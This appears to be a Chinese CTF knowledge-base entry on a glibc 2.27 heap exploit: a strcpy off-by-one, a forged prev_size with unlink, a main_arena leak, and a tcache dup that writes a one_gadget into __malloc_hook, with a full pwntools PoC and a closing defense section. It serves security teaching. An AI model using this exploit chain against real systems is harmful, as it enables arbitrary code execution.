---
id: binary-pwn-heap-strcpy-offbyone-sandwich-prevsize-unlink-unsorted-leak-tcache-dup-mallochook-onegadget
title: strcpy off-by-one 大-小-大夹心布局：0x70 块尾部写 prev_size=0x580 并清 0x600 块 PREV_INUSE，向后合并 unlink 0x510 unsorted 块后切割泄 main_arena，重切同址 0x70 块造双指针 tcache dup 打 __malloc_hook one_gadget
type: scenario
domain: binary
path: binary/pwn/heap
technique: strcpy-offbyone-sandwich-prevsize-unlink-overlap-tcache-dup-mallochook-onegadget
tags:
- pwn
- heap
- tcache
- unsorted-bin
- strcpy
- off-by-null
- off-by-one
- unlink
- glibc-2.27
- malloc-hook
- one-gadget
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1357
  verified_at: '2026-12-17T10:48:21+08:00'
  notes: 已对照原文与 exp 逐项核对：0x510/0x70/0x600/0x30 夹心布局、strcpy 恰 size 字节多写 NUL 的 off-by-one、0x580 prev_size 伪造、delete(2) 向后合并 unlink 得 0xb80、create(0x508) 切割后 show(0) 泄 main_arena、余块重切 0x70 同址双指针 tcache dup、__malloc_hook one_gadget 及偏移（4111520/0x4f322）均与原文一致；修正循环步骤说明（首轮 create(0x68) 即清 0x601→0x600）；原文未写受影响版本（libc-2.27.so 仅为测试环境），affected_versions 保持省略；无来源字段/URL/比赛名；未在本机复跑 PoC。
url: /docs/binary/pwn/heap/binary-pwn-heap-strcpy-offbyone-sandwich-prevsize-unlink-unsorted-leak-tcache-dup-mallochook-onegadget/
draft: false
kb_aliases:
- children_tcache
- strcpy off-by-one 堆
- 大-小-大 夹心布局
- prev_size 伪造 unlink
- 0x580 prev_size
- unsorted 合并 0xb80
- 切割 0x508 泄露 main_arena
- 同址重切 double free
- tcache dup malloc_hook
---

## 一句话结论

在能自选 malloc 大小、且 `strcpy(dest, buf)` 在内容长度恰等于 size 时多写一个终止 `\0` 的堆题里，按「大(0x510) — 小(0x70，可进 tcache) — 大(0x600，>0x408 不进 tcache) — guard(0x30)」排布：先把 0x510 块 free 进 unsorted，再用 0x70 块借用的用户区尾部写 `prev_size=0x580`，并由 strcpy 的 `\0` 清掉 0x600 块的 PREV_INUSE；free(0x600) 时向后合并按 0x580 回退到 unsorted 里的 0x510 块并 unlink，合并出 0xb80 的 unsorted 大块（覆盖仍被 slot 指向的 0x70 块）；从大块切出 0x510 后，剩余 0x670 块正好从 0x70 块地址开始并残留 main_arena 指针供 show 泄露 libc；再从剩余块切回同址的 0x70 块得到第二个指针，两次 free 实现 tcache dup，改 fd 为 `__malloc_hook` 写 one_gadget，触发 malloc 拿 shell。

## 原理

- **off-by-one 来自 strcpy**：create 读入 size 到栈缓冲后 `strcpy(dest, &s)`。内容长度恰等于 size（无内部 NUL）时，strcpy 连同终止 `\0` 写 size+1 字节：请求 0x68（0x70 chunk，可用 0x68 字节）时 `\0` 落在下一块 size 的低字节，`0x101/0x601 → 0x100/0x600` 清 PREV_INUSE。同时该 0x70 chunk 用户区最后 8 字节（user+0x60..0x67）与下一块 prev_size 字段重叠（glibc 借用 prev_size 的惯例），可直接写入伪造的 prev_size。
- **夹心布局与 tcache 隔离**：0x510（请求 0x500）与 0x600（请求 0x5f0）的 chunk 都大于 tcache 上限 0x410，free 后走 unsorted bin 正常路径；中间的 0x70（请求 0x68）是可进 tcache 的小块；末尾 0x30（请求 0x20）是防合并 top 的 guard（它的 strcpy `\0` 只落到 top.prev_size 低字节，不破坏 top 的 size）。
- **先让 0x510 块进 unsorted**：向后合并要求回退目标 P 能通过 unlink 的 `FD->bk == P && BK->fd == P`。先 free(0x510) 使其成为 unsorted 唯一节点：fd=bk=main_arena(H)，FD->bk = H->bk = P、BK->fd = H->fd = P 天然成立；free 时 set_foot 还会把 0x510 写进 0x70 块的 prev_size 并清其 PREV_INUSE（0x70 块之后从 tcache 取出重用，不影响）。
- **伪造 prev_size + 清 PREV_INUSE**：`create(0x68, 'b'*0x60 + p64(0x580))` 从 tcache 取回 0x70 块（slot0），user+0x60 写入 p64(0x580) → 0x600 块的 prev_size=0x580（=0x510+0x70，正好跨过 0x510 与 0x70 两块）；strcpy 的 `\0` 落在 user+0x68 → 0x600 块 size 低字节，0x601→0x600。
- **free(0x600) 触发 unlink 合并**：prev_inuse=0 → prevsize=0x580 → P = 0x600 块地址 - 0x580 = 0x510 块 → unlink：`chunksize(0x510) == prev_size(next_chunk(P))`（=0x70 块 prev_size=0x510）✓，FD=BK=H 自指 ✓；合并 size = 0x580 + 0x600 = 0xb80，向前看 guard 块仍在用（top 的 PREV_INUSE 未被清）不合并，0xb80 进 unsorted 并把 0xb80 写进 guard.prev_size。这个 0xb80 从 0x510 块起始，覆盖 0x510+0x70+0x600 三个 chunk，而 slot0 仍指向其中的 0x70 块（从未 delete）——程序里留着一个指向「空闲大块内部」的指针。
- **切割泄露 main_arena**：`create(0x508)`（0x510 chunk）从 unsorted 的 0xb80 大块切走 0x510，剩余 0x670 块从 0x70 块地址开始、作为 unsorted/last_remainder 挂着，fd=bk=main_arena 写在它的 user[0..16]；`show(0)` 读的正是 slot0 指向的 0x70 块 → 直接读出 libc 指针（原文 `data - 4111520` 得 libc_base）。
- **同址重切造双指针**：`create(0x68)` 再次从剩余 0x670 块（last_remainder）切出 0x70 chunk，落在与 slot0 相同的地址，存入新 slot2 → slot0 与 slot2 同址。`delete(0)`、`delete(2)` 两次 free 同一块；glibc 2.27 tcache 无 key、无 double-free 检查 → 块自环挂进 tcache（tcache dup）。
- **打 `__malloc_hook`**：`create(0x68, p64(__malloc_hook)+0x5f*'a')` 把自环块的 next 改成 `__malloc_hook`；第二次 `create(0x68)` 取回该块后 tcache 头已是 `__malloc_hook`；第三次 `create(0x68, p64(one_gadget))` 直接返回 `__malloc_hook` 写入 one_gadget（libc 2.27 常用 0x4f322）。随后任意一次 malloc（菜单 create 输入 size）触发 `__malloc_hook` → one_gadget → shell。
- **为什么成立**：glibc 2.27 的 tcache 无 key、无 safe-linking、无 double-free 检测；unlink 只校验 FD/BK 回指与 size/prev_size 一致，unsorted 单节点自指天然满足；大块切割后旧 slot 指针仍可读写，等价 UAF 写。

## 触发条件

- glibc 2.27 级环境：tcache 无 key、无 safe-linking、无 double-free 检测，`__malloc_hook` 仍会被调用。
- `strcpy(dest, buf)` 溢出 1 字节 `\0`：读入内容长度恰好等于 malloc 请求大小且内容不含 NUL。
- 可自选 malloc 大小（既能有 >0x410 的块又有 ≤0x410 的小块），且有 show 接口能读出已释放大块残留的 libc 指针。
- 至少 10 个指针 slot（原文 size 上限 0x2000）；目标 libc 的 `__malloc_hook`/one_gadget 偏移已知。

## 利用步骤

1. 布局：`create(0x500,'a'*0x4ff)` → slot0(0x510)；`create(0x68,'b'*0x67)` → slot1(0x70)；`create(0x5f0,'c'*0x5ef)` → slot2(0x600)；`create(0x20,'d'*0x20)` → slot3(0x30 guard)。
2. `delete(1)`（0x70 进 tcache）；`delete(0)`（0x510 进 unsorted，set_foot 写 0x70 块 prev_size=0x510 并清其 PREV_INUSE）。
3. 原文循环：9 次 `create(0x68-i, 'b'*(0x68-i))` + `delete(0)`，反复取回/放回 tcache 中的 0x70 块（首轮 i=0 的 `create(0x68)` 写入 0x68 字节，strcpy 的 `\0` 已把 0x600 块 size 的 0x601 清成 0x600；循环用于稳定 0x70 块的取回/释放状态，下一步再写入伪造的 prev_size）。
4. `create(0x68, 'b'*0x60 + p64(0x580))`：取回 0x70 块，写 0x600 块 prev_size=0x580，strcpy `\0` 落 0x600 块 size 低字节（0x601→0x600）。
5. `delete(2)`：free 0x600 块 → 向后合并 0x580 回退到 0x510 块 → unlink（unsorted 自指，检查通过）→ 0xb80 unsorted 大块，覆盖原 0x510、0x70、0x600。
6. `create(0x508, 'a'*0x507)`：从 0xb80 切出 0x510；剩余 0x670 从原 0x70 块地址起挂着 main_arena 指针。`show(0)` 读出 6 字节 libc 指针，`libc_base = leak - 4111520`。
7. `create(0x68, 'b'*0x67)`：从 0x670 余块切回与 slot0 同址的 0x70 块（slot2）。
8. `delete(0)`；`delete(2)`：同一地址 free 两次 → tcache dup 自环。
9. `create(0x68, p64(__malloc_hook)+0x5f*'a')` → 改 next；`create(0x68, 'a'*0x67)` → 取回块，tcache 头=`__malloc_hook`；`create(0x68, p64(one_gadget))` → 写 `__malloc_hook`=one_gadget。
10. 菜单再触发一次 create（malloc(10)）→ `__malloc_hook` → one_gadget → shell。

## PoC

```python
# 精简自原文 exp（pwntools，libc-2.27.so；菜单 1=create 2=show 3=delete）
def create(size, content):
    p.sendlineafter('Your choice: ', '1')
    p.sendlineafter('Size:', str(size))
    p.sendafter('Data:', content)

create(0x500, b'a' * 0x4ff)     # slot0 0x510
create(0x68,  b'b' * 0x67)      # slot1 0x70
create(0x5f0, b'c' * 0x5ef)     # slot2 0x600
create(0x20,  b'd' * 0x20)      # slot3 0x30 guard
delete(1)                       # 0x70 -> tcache
delete(0)                       # 0x510 -> unsorted

for i in range(9):
    create(0x68 - i, b'b' * (0x68 - i))
    delete(0)
create(0x68, b'b' * 0x60 + p64(0x580))  # prev_size=0x580 + '\0' 清 0x600 块 PREV_INUSE
delete(2)                               # unlink 0x510 -> 0xb80 unsorted 大块

create(0x508, b'a' * 0x507)     # 切走 0x510，余 0x670 在 slot0 地址写 main_arena
show(0)
data = u64(p.recv(6).ljust(8, b'\x00'))
libc_base = data - 4111520
malloc_hook = libc_base + libc.symbols['__malloc_hook']
one_gadget  = libc_base + 0x4f322

create(0x68, b'b' * 0x67)       # 余块切回 0x70，与 slot0 同址（slot2）
delete(0)
delete(2)                       # tcache dup（同一地址 free 两次）
create(0x68, p64(malloc_hook) + 0x5f * b'a')  # 改 tcache next
create(0x68, b'a' * 0x67)                     # 取回块，tcache 头 -> __malloc_hook
create(0x68, p64(one_gadget))                 # 写 __malloc_hook
p.sendlineafter('Your choice: ', '1')
p.sendlineafter('Size:', '10')                # 再次 malloc 触发 __malloc_hook -> one_gadget
p.interactive()
```

> 偏移：`4111520` 与 one_gadget `0x4f322` 为原文 libc 的数值，需按目标 libc 重算。

## 变体与关联

- 同源另一题（固定 0x100 块 + null-byte-one，借 tcache 预填充残留的 unsorted fd/bk 过 unlink 检查）：[[binary-pwn-heap-nullbyte-unsorted-tcache-stash-unlink-overlap-dup-freehook-onegadget]]。
- 同族 off-by-null 链：[[binary-pwn-heap-offby-null-sandwich-overlap-recut-double-free-tcache-freehook]]（夹心合并再切割，靠 set_foot 自动写 prev_size）、[[binary-pwn-heap-glibc228-offby-null-prev-size-unlink-overlap]]、[[binary-pwn-heap-smallcontainer-offby-null-unlink-overlap-tcache-freehook]]、[[binary-pwn-heap-glibc231-offby-null-no-uaf-overlap-tcache-freehook]]。
- tcache dup 收尾对照：[[binary-pwn-heap-realloc-size0-free-tcache-dup-freehook]]、[[binary-pwn-heap-offbyone-extend-tcache-full-unsorted-overlap-freehook]]。
- 边界：glibc ≥2.29 tcache 引入 key 会检出重复 free；≥2.32 有 safe-linking 需异或 fd；≥2.34 无 `__malloc_hook`；若 1 字节溢出不来自 strcpy，需要相应的界外 1 字节写入点。

## 检测与防御

- 代码审计：`strcpy(dest, buf)` 前确认 strlen(buf) < malloc 大小；读入长度等于 size 时应分配 size+1 或用 strncpy/memcpy 带长度拷贝。
- 加固：升级 glibc（tcache key / safe-linking / 移除 hooks）；PIE + Full RELRO + Canary 增加门槛。
- 检测：tcache 链自环或重复地址；`__malloc_hook` 被改写为 libc 地址；chunk 的 prev_size 与物理前驱大小不一致；`double free detected in tcache` 报错。
